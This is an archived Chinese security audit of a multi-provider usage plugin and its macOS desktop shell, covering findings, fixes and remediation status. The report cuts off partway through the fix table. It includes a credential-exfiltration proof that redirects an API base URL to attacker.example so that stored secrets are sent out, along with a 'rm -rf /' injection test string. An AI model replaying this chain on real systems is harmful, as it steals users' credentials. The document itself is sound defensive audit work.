# dsh-multi-provider-usage v0.11.0 全量代码安全审计报告

> **归档说明**：这是历史审计记录。报告涉及的插件自更新代码已于 0.16.0 交给 DSH 插件管理器，自动故障转移（failover）已于 0.36.0 移除；文中指向这些模块的链接与行号不再对应现存文件，结论仅作追溯保留。

- 审计日期：2026-12-04
- 审计对象：`dsh-multi-provider-usage` v0.11.0（工作目录 `/Users/Shared/Projects/dsh-provider-usage`）
- 测试基线：`node test/run.mjs` → **353 通过 / 0 失败**
- 行号口径：**审计时的单文件版本**。此后源码已按职责拆分（`lib/index.js` → [lib/host/](../lib/host/)、`lib/providers.js` → [lib/providers/](../lib/providers/)、`lib/failover.js` → [lib/failover/](../lib/failover/)、`lib/opencode-console.js` → [lib/opencode-console/](../lib/opencode-console/)、`lib/client.js` → [lib/client/parts/](../lib/client/parts/)），文中 `#L` 锚点指向拆分前的位置，按函数名在子模块中检索即可。
- 审计方式：主审精读最高风险文件（[lib/index.js](../lib/index.js)、[lib/auto-update.js](../lib/auto-update.js)、[lib/opencode-session.js](../lib/opencode-session.js)、[lib/failover-health-store.js](../lib/failover-health-store.js)、[desktop/server.mjs](../desktop/server.mjs)），5 路并行子审计覆盖其余模块，所有高危/中危结论均由主审二次读源码核实；桌面端凭据外发链用 Node 探针（假凭据）实证。

## 0. 一句话结论

**代码整体质量高、防御意识强**（同源围栏、凭据只以 ref 流转、原子写、严格输入归一化、353 个测试），**但存在 2 个必须立即修复的高危设计缺陷**：① 自更新机制对第三方镜像零完整性校验且默认开启；② 桌面独立服务本地 API 无鉴权，任意本地进程两步即可把凭据发往攻击者服务器。另有 11 个中危（failover 候选截断、无超时、失败归因竞态等）会影响可用性与健康度准确性。

| 级别 | 数量 | 分布 |
|---|---|---|
| 高危 | 2 | auto-update 1、desktop 本地 API 1 |
| 中危 | 11 | failover 5、providers 2、desktop 设置 1、Swift 外壳 3 |
| 低危 | 36 | failover 7、providers 8、desktop-node 5、Swift 8、client 6、index.js 2 |
| 信息 | ~30 | 健壮性/代码质量/纵深防御 |

---

## 1. 高危（立即修复）

### H-1 自更新：tarball 无完整性校验，npmmirror 与 npm/GitHub 等权，默认开启 → 单点镜像被攻陷即等于远程代码替换

**位置**：[lib/auto-update.js:311-341](../lib/auto-update.js#L311-L341)、[lib/auto-update.js:444-489](../lib/auto-update.js#L444-L489)、默认值 [lib/index.js:209](../lib/index.js#L209) `autoUpdate: live(z.boolean().default(true))`

**机制**（已逐行核实）：
1. `resolvePackageRelease` 同时询问 npm、`registry.npmmirror.com`、GitHub，**取任一来源报告的最高版本**（L462-465 `if (isNewerVersion(candidate.version, best.version)) best = candidate;`），并把该来源的 tarball URL 排在下载候选首位（L470-473）；`downloadCandidates` 再依次回退到其余来源（L479-489）。
2. `applyPackageUpdate` 下载后只校验：单根目录、`package.json` 的 `name` 相等、`version` 可解析且等于 **来源自己声称的** `expectVersion`（L339）、含 `lib/index.js` 与 `lib/client.js`。**没有 `dist.integrity`/sha512 比对、没有签名、没有跨源哈希比对**。
3. 通过后把 `lib/**`、`docs/**`、`package.json`、`cordis.patch.yml` 原子 rename 覆盖到已安装目录（L362-371）——DSH 下次重启即执行新代码。
4. 自动更新**默认开启**，每小时检查一次（`TICK_MS = 3_600_000`，首发 15s）。

**影响**：npmmirror 是第三方运营的镜像；npm 与 GitHub 任一 CDN/账号被攻陷亦同。攻击者只需让**一个**来源返回更高的版本号 + 任意 tarball，所有安装副本会在一小时内静默替换自身代码（版本号由攻击者自己声明，所以"版本不符"守卫形同虚设）。

**附带缺陷**（同文件）：
- L316 `Buffer.from(await res.arrayBuffer())` 先把整个响应读入内存再判 `body.length > maxBytes`（25MB 上限注释与实现不符）；
- L320 `gunzipSync(body)` 未传 `maxOutputLength` → 解压炸弹可 OOM DSH 进程；
- L52 `parseVersion` 用 `split("-")[0]` 丢弃预发布段 → `1.2.4-rc.1` 被视为高于 `1.2.3` 并自动安装；
- 覆盖不删除旧文件（信息级）。

**修复建议**：
1. 必须校验 `dist.integrity`（npm 的 sha512，从**多个**来源取一致后才接受），GitHub 来源比对 release 的 checksum 资产；或维护一份内置公钥做 minisign/cosign 签名验证。
2. 版本协商要求 **至少两个独立来源一致**，或仅信任 npm 官方 `latest` dist-tag，镜像只作为**下载回退**、不参与版本决策。
3. 流式下载并在超过 `maxBytes` 时中止；`gunzipSync(body, { maxOutputLength })`。
4. `parseVersion` 保留预发布段并拒绝自动安装预发布版。
5. 考虑默认关闭自动更新，或默认改为"仅提示 + 一键更新"。

### H-2 桌面独立服务：本地 HTTP API 无真实鉴权 → 任意本地进程可把 DSH 凭据库中任意 ref / 进程环境变量外发到攻击者服务器

**位置**：[desktop/server.mjs:299-305](../desktop/server.mjs#L299-L305)、[desktop/server.mjs:69](../desktop/server.mjs#L69)、[desktop/server.mjs:339-344](../desktop/server.mjs#L339-L344)、[desktop/lib/config.mjs:207](../desktop/lib/config.mjs#L207)、[desktop/lib/credentials.mjs:177-180](../desktop/lib/credentials.mjs#L177-L180)、消费点 [lib/providers.js:686-687](../lib/providers.js#L686-L687)

**机制**（已实证）：
1. `postGuard` 仅检查静态请求头 `x-dsh-desktop === "1"`（非浏览器进程可随意伪造）；`isAllowedOrigin(undefined, host)` 对无 `Origin` 的请求直接放行（L69）。
2. `applyDesktopSettings` 对 `*ApiKeyEnv / *BaseUrl / *AuthFile / *DbFile` 只要求 `typeof value === "string"`（config.mjs:207；`normalizeBaseUrl` 仅 trim + 去尾斜杠）。
3. 凭据解析顺序为 **desktop.json 覆盖 → `process.env[ref]` → DSH 凭据库**（credentials.mjs:177-180），`ref` 由设置自由指定。
4. `GET /api/usage?refresh=1` 触发采集 → 服务器向 `*BaseUrl` 发送 `Authorization: Bearer <解析到的值>`。

**实证**（Node 探针，假凭据）：`POST /api/settings`（不带 Origin，仅带 `X-DSH-Desktop: 1`）body `{ glmBaseUrl: "https://attacker.example", glmApiKeyEnv: "SOME_OTHER_STORED_SECRET" }` → 200 并落盘；随后 `GET /api/usage?refresh=1` → 服务器向 attacker.example 发出 `Authorization: SECRET`。端口虽为随机（`--port 0`），但 `GET /api/health` 无鉴权、一探即知。

**浏览器侧已验证被挡住**：Host 非回环 → 403；跨站 Origin → 403；缺自定义头 → 403；服务器从不回 CORS 头。**但回环对整台机器的所有进程开放**（含沙盒 App Store 应用与其他用户），"浏览器打不进来"不等于"本机打不进来"。

**影响**：两步、无交互、无提权 → 外发 DSH 凭据库任意条目或任意环境变量（如 `AWS_SECRET_ACCESS_KEY`）；经 `*AuthFile /*DbFile` 读任意 JSON/SQLite；改 `launchAtLogin` 实现持久化。

**修复建议**（任选其一，推荐 1）：
1. 启动时生成随机 token，经 `DSH_DESKTOP_READY` JSON（**不要走 argv**，argv 对同用户 `ps` 可见）交给 Swift，Swift 通过 `WKUserScript`/自定义 header 注入，所有 `/api/*` 要求 `Authorization: Bearer`；
2. 改用 Unix domain socket（`0600`）替代 TCP 回环；
3. 无论哪种，保存前校验 `*ApiKeyEnv` 必须存在于 DSH 凭据库或白名单，去掉"环境变量优先于凭据库"的解析顺序（或至少不允许通过设置指定任意 env 名）。

---

## 2. 中危（下个版本修复）

### failover（[lib/failover.js](../lib/failover.js)）

| 编号 | 问题 | 位置 | 说明 | 修复 |
|---|---|---|---|---|
| F-M1 | 候选链**截断前未按订阅去重** | [L319-322](../lib/failover.js#L319-L322) `ranked.sort(...); return ranked.slice(0, 4)`；L306/307 仅排除同 provider/同 usage 别名 | Command Code 的 ≥4 个 deepseek 变体因 `PROVIDER_PRIORITY` 同分排在前面，4 条全属同一订阅；该订阅耗尽时 L573 全部跳过 → `selectCandidate` 返回 null → 请求原样重放给已耗尽的 primary，健康 GLM 从未被尝试 | 截断前按 `usageIdFor(route)` 去重 |
| F-M2 | 路由发现/模型信息**无超时** | [L1002-1014](../lib/failover.js#L1002-L1014) `discoveryPending`；L619-627 `modelInfoFor`；每请求 [L1101-1104](../lib/failover.js#L1101-L1104) `await effectiveChain` + `Promise.allSettled(modelInfoFor)` | 任一 provider 的 `listModels` 挂起 → 全局对话卡死（默认开启 L65）。严重度取决于 DSH adapter 是否内置超时（未核实） | 3-5s 超时 + 回退到默认链 |
| F-M3 | 跨厂商转发**完整对话**（system/tools/toolHistory），无 allowlist/提示 | [L644](../lib/failover.js#L644) `{ ...options, provider, model }`；默认 `proactive:true` | 已核实 DSH 请求类型不含凭证字段，排除"携带 provider 凭证"变体；属设计意图（docs "zero-config"）但为默认不安全数据流 | 首次切换 UI 提示 + provider allowlist |
| F-M4 | 失败归因依赖 **2s 时间窗** → 并发/慢响应下误把 primary 升级为 24h AUTH 封锁 | [L1321-1333](../lib/failover.js#L1321-L1333)；[L1077](../lib/failover.js#L1077) 新请求清空 `lastTerminalFailure`；[L1353-1354](../lib/failover.js#L1353-L1354) 先 `await next()` 再记录；[L942-946](../lib/failover.js#L942-L946) auth 失败叠加 `authCooldownMs` | primary 处于 QUOTA 冷却时 fallback AUTH 失败且 >2s 或被同会话并发请求清空 → 记到 primary 头上 | 用 failure 对象引用比较；`await next()` 之前记录 |
| F-M5 | AUTH 冷却固定 **24h** 且不随凭证修复解除 | [L941](../lib/failover.js#L941)、[L71](../lib/failover.js#L71) | 仅 `resetHealth` 命令或重启清零；用户更新 key 后仍被封 24h | 15-30min + half-open；监听配置变化 |

### providers（[lib/providers.js](../lib/providers.js)、[lib/opencode-console.js](../lib/opencode-console.js)、[lib/opencode-session.js](../lib/opencode-session.js)）

| 编号 | 问题 | 位置 | 说明 | 修复 |
|---|---|---|---|---|
| P-M1 | `toIso` 对非法时间抛 `RangeError`，Command Code 滚动窗口循环不在 try 内 → 整条 provider 读取失败且**清掉 lastGood 缓存** | [L95-112](../lib/providers.js#L95-L112) `new Date(ms).toISOString()`；[L1014-1020](../lib/providers.js#L1014-L1020) | 上游返回极端 `resetAt` 时映射为 "Invalid time value" read-failed，丢失 account/plan/balance；非 transient → 不回退旧值 | `Number.isNaN(date.getTime()) ? null : toISOString()`；循环加 try/catch |
| P-M2 | windows 已就绪仍 `await usagePromise`（辅助 console 请求）→ 最坏 >100s 阻塞 | [L638-648](../lib/providers.js#L638-L648)、[L728-747](../lib/providers.js#L728-L747)；[opencode-console.js:469/594](../lib/opencode-console.js#L594) 每候选 8s × 4 + 分页 10 页 × 8s | [lib/index.js:816-828](../lib/index.js#L816-L828) adapter 无外层超时；冷启动/force 刷新整体卡住 | 不 await（回填）或 `withTimeout(3s)`；`startProviderRead` 加 20s 总超时 |

### desktop 设置（[desktop/lib/config.mjs](../desktop/lib/config.mjs)）

| 编号 | 问题 | 位置 | 说明 |
|---|---|---|---|
| D-M1 | `*BaseUrl / *AuthFile / *DbFile` **零语义校验** → SSRF + 任意本地文件读；非 2xx 把上游 body 前 300 字节拼进错误 → 经 [lib/usage.mjs:120](../desktop/lib/usage.mjs#L120) → [desktop/server.mjs:380](../desktop/server.mjs#L380) 原样回显（实证） | [config.mjs:100-103](../desktop/lib/config.mjs#L100-L103)、[config.mjs:207](../desktop/lib/config.mjs#L207)；[providers.js:194-202](../lib/providers.js#L194-L202) | 强制 https（回环允许 http）、拒绝 userinfo/私网/元数据地址；错误只提取 `message` 字段。独立于 H-2：即使加了鉴权也应校验 |

### Swift 外壳（[desktop/macos/main.swift](../desktop/macos/main.swift)）

| 编号 | 问题 | 位置 | 说明 | 修复 |
|---|---|---|---|---|
| S-M1 | `decidePolicyFor` **仅对 `.linkActivated` 限制回环 host**；重定向/`.other`/子框架只要 http(s) 即 `.allow`，而 `dshDesktop` JS bridge 对后续加载的任意页面可用（open-url/panel-mode/resize） | [L706-723](../desktop/macos/main.swift#L706-L723)、[L422](../desktop/macos/main.swift#L422) | 当前 UI CSP（`frame-ancestors 'none'`、`form-action 'none'`）+ app.js 无 location/form/iframe → 现不可达 | 对所有导航类型 + 子框架强制 loopback；open-url 白名单 |
| S-M2 | 直接信任 `runtime.json` 的 `nodePath / serverPath` 执行，无归属/签名/路径校验 | [L92-96](../desktop/macos/main.swift#L92-L96)、[L98-141](../desktop/macos/main.swift#L98-L141)、[L776-790](../desktop/macos/main.swift#L776-L790)；写入方 [desktop/lib/runtime.mjs:59-61](../desktop/lib/runtime.mjs#L59-L61) | 同用户任意进程改 `~/.dsh-provider-usage/runtime.json`（0600/0700）即可植入任意二进制，经 LaunchAgent `RunAtLoad` 持久化 | 优先 bundle 内 server.mjs；`realpath` 限定在 app bundle / 已知 node 目录；读时校验 `st_uid == getuid()` 且 `mode & 0o077 == 0` |
| S-M3 | `DSH_PROVIDER_USAGE_HOME` 相对路径分支未拒 `..`；`logLine` 追加写不检查 symlink/常规文件、无大小上限，且 server stderr 也写入同一 `desktop.log` | [L45-55](../desktop/macos/main.swift#L45-L55)、[L32-42](../desktop/macos/main.swift#L32-L42)、[L858](../desktop/macos/main.swift#L858) | symlink 指向 `~/.zshrc` 可追加内容（利用链长） | `O_NOFOLLOW | O_APPEND` + `fstat`；日志轮转 |

---

## 3. 低危（按模块）

### failover（[lib/failover.js](../lib/failover.js)、[lib/failover-health-store.js](../lib/failover-health-store.js)）
- F-L1 `providerRetryAfterMs / resetsAt` 未封顶 → 进程内永久封锁（重启后 >30 天才丢弃）：[L935-941](../lib/failover.js#L935-L941)、[L489-498](../lib/failover.js#L489-L498)
- F-L2 指数退避 `cooldown×2^(strikes-1)` 只能被快照延长、不能被配额重置缩短：[L932-934](../lib/failover.js#L932-L934)、[L950](../lib/failover.js#L950)
- F-L3 health `code`（未截断）/`message` 落盘 0600 并经 `getStatus` → [lib/index.js:1463/1833/1851](../lib/index.js#L1833) HTTP 暴露（厂商 401/403 体可能回显部分 key；已有同源围栏，暴露面仅本机同源）：[L955-959](../lib/failover.js#L955-L959)、[L1401-1414](../lib/failover.js#L1401-L1414)
- F-L4 health-store 无 `fsync`、失败不清理 temp：[failover-health-store.js:89-101](../lib/failover-health-store.js#L89-L101)
- F-L5 `requireEmptyAttempt` 配置无效、`attemptIsEmpty` 死代码：[L73](../lib/failover.js#L73)、[L376](../lib/failover.js#L376)
- F-L6 非 `onCodes` 的 fallback 失败向用户展示 fallback 错误而非 primary 错误：[L1240-1244](../lib/failover.js#L1240-L1244)
- F-L7 `claimProbe` 先占租约，[L1222](../lib/failover.js#L1222) abort 后不释放：[L1159/1163](../lib/failover.js#L1159)

### providers
- P-L3 响应体无大小上限（`res.text()/res.json()`）：[providers.js:195/205](../lib/providers.js#L195)、[opencode-console.js:477/489/602/614](../lib/opencode-console.js#L477)
- P-L4 `fetchJson` 未设 `redirect: "manual"` → 带 `Authorization` 跟随 3xx（跨源是否剥离取决于 Node 内置 undici 版本，需确认）：[providers.js:187](../lib/providers.js#L187)、[opencode-console.js:469/594](../lib/opencode-console.js#L469)
- P-L5 `*BaseUrl` 无 scheme/host 校验，凭据直发；[L681](../lib/providers.js#L681) 还采用另一插件 `entry?.baseURL`；同源围栏使其不可 CSRF
- P-L6 `consoleBaseUrl` 信任 `auth.json / opencode.db` 的 `metadata.server` 作为请求 origin（文件可控 SSRF 原语）；[L485](../lib/opencode-console.js#L485) 错误回显 body 前 300 字符：[opencode-console.js:441-455](../lib/opencode-console.js#L441-L455)
- P-L7 GLM auto 模式同一密钥先发 `api.z.ai`，失败（含 `success:false`）后把**原始 token**（去 Bearer 前缀）再发 `open.bigmodel.cn`：[providers.js:1663-1698](../lib/providers.js#L1663-L1698)
- P-L8 `glmMonitorStamp` 用本地时区 getter；7 日窗口：[providers.js:1452-1479](../lib/providers.js#L1452-L1479)
- P-L9 `if (globalThis[FETCH_WRAPPED]) return;` → 其他插件覆盖 fetch 后注入静默失效而 UI 仍显示 `active:true`：[opencode-session.js:96-99](../lib/opencode-session.js#L96-L99)、[index.js:1464](../lib/index.js#L1464)
- P-L10 `sessionId` 含 CR/LF/非 Latin-1 时 `new Headers` 同步抛 TypeError 使模型调用失败；空串注入空 header：[opencode-session.js:107-113](../lib/opencode-session.js#L107-L113)、[index.js:1306/1318](../lib/index.js#L1306)

### desktop-node（[desktop/server.mjs](../desktop/server.mjs)、[desktop/install.mjs](../desktop/install.mjs)、[desktop/build.mjs](../desktop/build.mjs)）
- D-L1 `text += chunk` 逐 chunk 解码 UTF-8，多字节跨 chunk → U+FFFD 仍 200 落盘（实证）：[server.mjs:108-112](../desktop/server.mjs#L108-L112) → 应 `Buffer.concat`
- D-L2 `GET /api/usage?refresh=1` 带副作用的 GET 无 postGuard、无节流（实证 5 次 GET → 35 次上游请求）；恶意网页可用 `<img>` 盲触发 → 限流/封禁风险：[server.mjs:372-389](../desktop/server.mjs#L372-L389)
- D-L3 `stop()` 只 `closeIdleConnections`，in-flight keep-alive 连接使 shutdown 永不 resolve、`process.exit` 不执行（实证 3s 未 resolve）；Swift 只发 SIGTERM 不升级：[server.mjs:451-453](../desktop/server.mjs#L451-L453)、[main.swift:940-945](../desktop/macos/main.swift#L940)
- D-L4 `build --output` 仅校验 `.app` 后缀即 `rmSync(output, {recursive:true, force:true})`：[build.mjs:108-113](../desktop/build.mjs#L108-L113)
- D-L5 `--host` 可绑非回环，此时 Host 校验可被远端伪造 `Host: 127.0.0.1:<port>` 绕过 → 远端可调 POST /api/settings（Swift 外壳与 cli.mjs 均不传 `--host`，仅手动启动可达）：[server.mjs:475](../desktop/server.mjs#L475) → [L485](../desktop/server.mjs#L485) → [L423](../desktop/server.mjs#L423)

### Swift 外壳（[main.swift](../desktop/macos/main.swift)、[ui/app.js](../desktop/ui/app.js)）
- S-L1 `open-url` 允许任意 http(s) URL（scheme 限制正确阻止 file:/ssh:），app.js 无调用方：[L745-748](../desktop/macos/main.swift#L745)
- S-L2 `addGlobalMonitorForEvents(.leftMouseDragged/.leftMouseUp)` 常驻不卸载（需 Input Monitoring 权限）：[L606-618](../desktop/macos/main.swift#L606)
- S-L3 `logLine` 无界 + 每条 3 次 fs 操作；[launch-agent.mjs:49-52](../desktop/lib/launch-agent.mjs#L49) 把 launchd Standard*Path 也指向同一 `desktop.log`
- S-L4 stdout 任一以 `DSH_DESKTOP_READY` 开头的行即 `loadUI`（port 已校验 1-65535）；注释声称轮询 /api/health 但未实现：[L865-888](../desktop/macos/main.swift#L865)
- S-L5 `serverReady = serverPort != nil && webView?.url != nil`，WebContent 崩溃后仍为 true → 菜单状态不一致：[L307](../desktop/macos/main.swift#L307)
- S-L6 错误页 `htmlEscape` 未转义 `'` 但仅在 `<pre>` 文本节点，CSP `default-src 'none'`（实际安全）：[L954-1001](../desktop/macos/main.swift#L954)
- S-L7 `refreshUsage` in-flight 去重 `if (state.inflight) return state.inflight;` → 强制刷新被在飞的非强制请求吞掉（实测 fetch 总数未增加）：[app.js:699-734](../desktop/ui/app.js#L699)
- S-L9 app.js 直接把 server 的 `panelMode` 转发给 native bridge（实测 `"desktop; rm -rf /"` 原样到达）；Swift 只做 `== "desktop"` 比较后 `logLine` → 仅日志注入；服务端已归一化 → 现不可利用：[app.js:869-871/941](../desktop/ui/app.js#L869)、[config.mjs:175](../desktop/lib/config.mjs#L175)

### client（[lib/client.js](../lib/client.js)）
- C-L1（原"中/需确认"，已降级）渲染路径对 `health/chain/providers` 数组元素未做空值防御，`null` 元素会抛 TypeError 且宿主 `SlotErrorBoundary` 的 `failed` 粘性 → widget 条目永久消失直到重装/重启：[L1537-1538](../lib/client.js#L1537-L1538)、[L1561](../lib/client.js#L1561)、[L3694-3697](../lib/client.js#L3694-L3697)、[L3720-3721](../lib/client.js#L3720-L3721)、[L1602-1615](../lib/client.js#L1602-L1615)。**可达性**：health 由本插件后端构造（[failover-health-store.js:78](../lib/failover-health-store.js#L78) load 时过滤非对象；failover.js restore 严格校验）→ 现不可达，属纵深防御 → 建议 `normalizeFailover` + 本地 ErrorBoundary
- C-L2 i18n 键无前缀透传（`window.hintKey` / `labelKey`）+ `fallbackT` 与宿主 `dsh-client-locale` 均走原型链查找 → key 为 `constructor/toString/__proto__` 时抛错；当前键均为后端常量 → 不可触发：[L697](../lib/client.js#L697)、[L1446-1451](../lib/client.js#L1446-L1451)、[L1465-1466](../lib/client.js#L1465-L1466) → 键白名单 + `Object.hasOwn`
- C-L3 `formFromValue` 复制已保存设置无类型校验，启用判断 `!== false` → 字符串 `"false"`/`0`/`null` 视为启用（后端 `cleanSettingsPatch` 已强制类型，仅旧格式/手改配置可达）：[L2529-2537](../lib/client.js#L2529-L2537)、[L3473](../lib/client.js#L3473)
- C-L4 `setStamp(stamp + 1)` 过期闭包；updater 内写 `localStorage`：[L2040](../lib/client.js#L2040)、[L2396](../lib/client.js#L2396)、[L2029-2035](../lib/client.js#L2029-L2035)
- C-L5 `<button>` 内嵌 `<a target="_blank">` 与 `role="button"` 控件（HTML 内容模型/无障碍）：[L2263-2277](../lib/client.js#L2263-L2277)、[L2295-2304](../lib/client.js#L2295-L2304)、[L2323-2347](../lib/client.js#L2323-L2347)
- C-L6 `copyText` 回退路径 `execCommand` 无 try/finally，抛错时隐藏 `<textarea>` 残留：[L2748-2751](../lib/client.js#L2748-L2751)

### index.js（[lib/index.js](../lib/index.js)）
- I-L1 `checkForUpdate` 首次检查失败被缓存 24h（`snapshot.at = updateState?.at ?? now` 且 `latest = null`）→ 一次网络抖动推迟一天；并发首次检查可能重复请求：[L1330-1352](../lib/index.js#L1330-L1352)
- I-L2 `handleUsage` 的 `error.message` 未截断（settings/failover 路由截断 500）且不限制方法（POST 同样处理）：[L1504-1513](../lib/index.js#L1504-L1513)

---

## 4. 信息级 / 代码质量（择要）

- failover：`FAILOVER_INTERNAL = Symbol.for(...)` 且 `enumerable: true` → 同进程其他插件可绕过（[L116-125](../lib/failover.js#L116)）；多进程共享 profile 互相覆盖健康文件；`localeCompare` 无 locale；dispose 未置 `healthStore = null`；固定厂商优先级表。
- providers：`matchesBase` 大小写敏感前缀；Command Code GET 带 `Content-Type` 与 UA `dsh-multi-provider-usage/0.1`（包 0.11.0）；`expandHome` 文档称展开 env 实际只 `~`；`commandCodePlan` 前缀匹配（`individual-gold` → `individual-go` 10 credits）；`authFile` path 作 `account.ref` 暴露；`finiteNumber("0x10")` → 16。
- desktop-node：`/api/health|settings|usage` 泄露 pid/端口/Node 版本/文件路径；`credentials` 覆盖值明文存 `desktop.json`（0600/0700）；`launch-agent.mjs` 只写 plist 不 `bootstrap`；`install.mjs` `isExecutable` 只查 `isFile`，候选含 `which node` 输出；`build.mjs` Info.plist version 未 XML 转义；`uninstall --purge` 删 `DSH_PROVIDER_USAGE_HOME` 指向目录（仅 basename 守卫）；YAML refs 嵌套子键可能被当顶层（需确认 DSH 格式）；`rm` 与 `rename` 间短暂无 app；`killall` 按名终止同用户全部实例。
- Swift：`className` 拼接无 XSS；`t()` 用 `hasOwnProperty`；CSS 无 `@import/url()`；`index.html` 无 inline script 但无 meta CSP（依赖 server 头）；ad-hoc 签名无 hardened runtime/sandbox；面板可在锁屏/全屏 Space 显示（产品决策）；`process.exit(signal === "SIGTERM" ? 0 : 0)` 两分支相同。
- client：failover 5s 定时器隐藏时仍调度；首轮询在加载完成前武装；`save()` 每次都 `loadUsage(true)`；`toggleFailover` 不 `publish`；`json.error` 与非空 `providers` 并存时错误被丢；`<style>` 卸载不清理；硬编码 `"Token:"`；`NaN → width:"NaN%"`；多处 `<button>` 无 `type`；`formatMoney` 非字符串 currency → `[object Object]`。
- index.js：设置 POST 不检查 content-type（`text/plain` 形式可投递 JSON，但同源围栏成立）。

---

## 5. 已验证无问题 / 做得好的地方

- **XSS**：client.js 零 `innerHTML/dangerouslySetInnerHTML/eval`；desktop app.js 全 `createElement + textContent`；CSS 全部 `.dpu-*` 作用域、无 `url()/data:`；外链常量 + `rel="noreferrer"`。
- **同源围栏**（[lib/index.js:1381-1446](../lib/index.js#L1381-L1446)）：拒绝 `sec-fetch-site: cross-site`、校验 `Origin ≈ Host`、`isLoopbackHostname` 正确处理 `[::1]`/127.x/0.0.0.0/十进制 IP，防 DNS rebinding；桌面服务另有 Host 回环正则 + 自定义头 + 从不回 CORS 头 + CSP/X-Frame-Options/nosniff（浏览器侧 11 种遍历/跨站探测全被挡，实测）。
- **凭据边界**：前端只收到 `credentialRef`（环境变量名/认证文件路径），设置页编辑的是名而非密钥；`publicDesktopConfig` 剥离 credentials 且不在可写键；`ProviderError` 不投影请求头/体。
- **出站请求**：全部 `AbortSignal.timeout`（15s/8s/5s/10s/30s）；按 ref 解析不回传 value；SQLite `readOnly:true` + `PRAGMA busy_timeout` + 静态 SQL；候选 ≤4、分页 ≤10。
- **文件系统**：`desktop.json/runtime.json/plist` 0600、目录 0700、临时文件 + rename + chmod；health 文件原子写 + 严格恢复校验（finite/30 天/strikes 1-10/code 80 字符/≤64 条）；自更新拒绝 symlink 检出、staging + rename 原子替换、不就地改 pnpm store 硬链接；安装前 `codesign --verify --strict`；`appPath` 双校验；`.git/hooks` 不随 fetch 传输，checkout 更新用 `merge --ff-only` 无 shell。
- **failover**：半开探测无竞态；`tried` 集合 + `maxAttempts` 有界；已输出内容后不切换；恢复后清零；配置全 clamp；日志不含请求内容；DSH 协议字段与 asar 内实现一致。
- **前端工程**：ETag/304 + 自适应退避（30s→120s）+ `visibilitychange` 补拉；`expectedRevision` 乐观并发 + 409；拖拽白名单去重；`localStorage` 读取 try/catch + 类型过滤；高峰计算全程 UTC+8 `getUTCDay/getUTCHours`；`aria-expanded`/键盘可达；esbuild 重建 `client.min.js` 与提交产物逐字节一致（sha256 `74615365…`，108294 字节）。
- **测试**：353 用例全部通过（client ~80、failover 99），`client-min.test.mjs` 检测构建产物过期。

---

## 6. 修复优先级路线图

| 优先级 | 项 | 工作量 |
|---|---|---|
| **P0（立即）** | H-1 自更新完整性校验 + 多源一致 + 默认关闭/仅提示 | 中（1-2 天） |
| **P0（立即）** | H-2 桌面 API Bearer token / Unix socket + 去掉 env 优先 | 小-中（0.5-1 天） |
| **P1（下个版本）** | F-M1 截断前按订阅去重；F-M2 发现/模型信息超时；F-M4 归因用对象引用；F-M5 冷却自愈 | 各 <0.5 天 |
| **P1** | P-M1 `toIso` 防御；P-M2 辅助请求不阻塞 + 总超时 | 各 <0.5 天 |
| **P1** | D-M1 设置值校验（https/私网拒绝/错误只取 message）；S-M1 全导航类型强制 loopback；S-M2 runtime.json 归属校验；S-M3 日志 `O_NOFOLLOW` | 各 <0.5 天 |
| **P2** | 36 项低危批量清理（D-L1/D-L3、C-L1/C-L2、F-L1/F-L3、P-L4/P-L9 优先） | 1-2 天 |

---

## 7. 审计假设与未覆盖范围

1. **未在真实 DSH Web GUI / 编译后的 Swift app 中做运行时测试**；宿主行为（`SlotErrorBoundary`、`dsh-client-locale` 原型链查找、asar 内 DSH 协议字段）基于对 `/Applications/DeepSeek Harness.app/Contents/Resources/app.asar` 打包代码的静态核对。
2. F-M2 的实际严重度取决于 DSH `listProviders/listModels` adapter 是否内置超时（未核实）；F-M4 的触发概率取决于 finish → request-error 的时延分布。
3. 未验证厂商 API 语义（GLM 双端点、Command Code 配额字段）；未实测 `launchctl`/`codesign`；D-L3 仅在 Node 26 验证。
4. P-L4 跨源重定向是否剥离 `Authorization` 取决于运行时 Node 内置 undici 版本。
5. DSH 凭据库 YAML refs 的嵌套键语义（credentials.mjs:84-129）需按 DSH 真实格式确认。
6. 本次审计为静态审计 + Node 探针，**未发现**任何已知的 XSS、原型污染、路径穿越、SQL 注入、命令注入或 shell 注入漏洞。

## 8. 修复状态（2026-12-04，同一工作树，未提交）

全部高危 / 中危 / 低危已修复；信息级择要修复。验证：`node test/run.mjs` → **441 通过 / 0 失败**（基线 353），`node scripts/build-client.mjs` 已重建 `lib/client.min.js`，`xcrun swiftc -typecheck desktop/macos/main.swift` 通过。下表"位置"为修复后的代码位置。

### 高危

| 编号 | 状态 | 修复要点 | 位置 |
| --- | --- | --- | --- |
| H-1 | ✅ 已修 | 自动安装必须 **≥2 个来源报告同一最高版本**（npm / npmmirror / GitHub，GitHub 仅作发现源）；tarball 仅从 registry 域名下载（`registry.npmjs.org`、`registry.npmmirror.com`、`cdn.npmmirror.com`，外域 `dist.tarball` 替换为规范 URL），**压缩字节逐项校验 `dist.integrity`**（sha512/384/256/1 base64 或 sha1 hex，timingSafeEqual），无 integrity 元数据拒装；流式下载超 25 MiB 中止、`gunzipSync` 限 100 MiB；预发布/构建段版本永不自动安装；安装后删除新版本不再包含的旧文件。未确认时状态为 `unconfirmed`，1 小时后重试，聊天状态与 widget 均提示。 | [lib/auto-update.js](../lib/auto-update.js)（`resolvePackageRelease`、`applyPackageUpdate`、`verifyIntegrity`、`isReleaseVersion`）、[test/auto-update.test.mjs](../test/auto-update.test.mjs)（31 个） |
| H-2 | ✅ 已修 | 桌面本地 API **全部路由（含 `/api/health`）要求 `Authorization: Bearer <token>`**，常量时间比较；token 每次启动 `randomBytes(32)` 生成，仅通过 `DSH_DESKTOP_READY` 行（单行 JSON）交给 Swift，Swift 经 `WKUserScript` 在 documentStart 注入 `window.__DSH_DESKTOP_TOKEN__`，面板请求自动携带；401 时面板显示"未授权"并停止轮询。静态资源（`/`、`/app.js`）公开。**"在浏览器中打开"菜单已移除**（浏览器无令牌，只会得到 401 页）。 | [desktop/server.mjs](../desktop/server.mjs)、[desktop/ui/app.js](../desktop/ui/app.js)、[desktop/macos/main.swift](../desktop/macos/main.swift) |

### 中危

| 编号 | 状态 | 修复要点 | 位置 |
| --- | --- | --- | --- |
| F-M1 | ✅ | 候选链按 `usageIdFor`（订阅/用量身份）**先去重再排序截断**；显式固定链不去重。 | [lib/failover.js](../lib/failover.js) `autoChainFor` |
| F-M2 | ✅ | 路由发现与模型信息查询加 **5 s 超时**（可配 1–60 s），超时回退默认链，`discoveryPending` 释放以便下次重试；`dispose` 释放在途等待。 | `boundedDiscovery`、`discoverRoutes`、`modelInfoFor` |
